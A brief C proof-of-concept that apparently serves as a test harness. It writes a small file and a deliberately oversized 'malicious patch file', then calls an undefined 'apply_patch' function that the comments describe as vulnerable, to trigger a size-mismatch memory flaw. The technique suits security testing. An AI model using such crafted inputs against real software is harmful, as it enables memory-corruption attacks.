#include <stdio.h>
#include <stdlib.h>

int main() {
    // Create a small old file
    FILE *old_fp = fopen("old_file.bin", "wb");
    char old_data[10] = "123456789";
    fwrite(old_data, sizeof(char), 10, old_fp);
    fclose(old_fp);

    // Create a malicious patch file with a large size
    FILE *patch_fp = fopen("patch_file.patch", "wb");
    unsigned int patch_size = 20; // Intentionally larger than old file
    fwrite(&patch_size, sizeof(patch_size), 1, patch_fp);
    char patch_data[20] = "malicious_patch_data";
    fwrite(patch_data, sizeof(char), patch_size, patch_fp);
    fclose(patch_fp);

    // Now run the vulnerable function
    apply_patch("old_file.bin", "patch_file.patch");

    return 0;
}
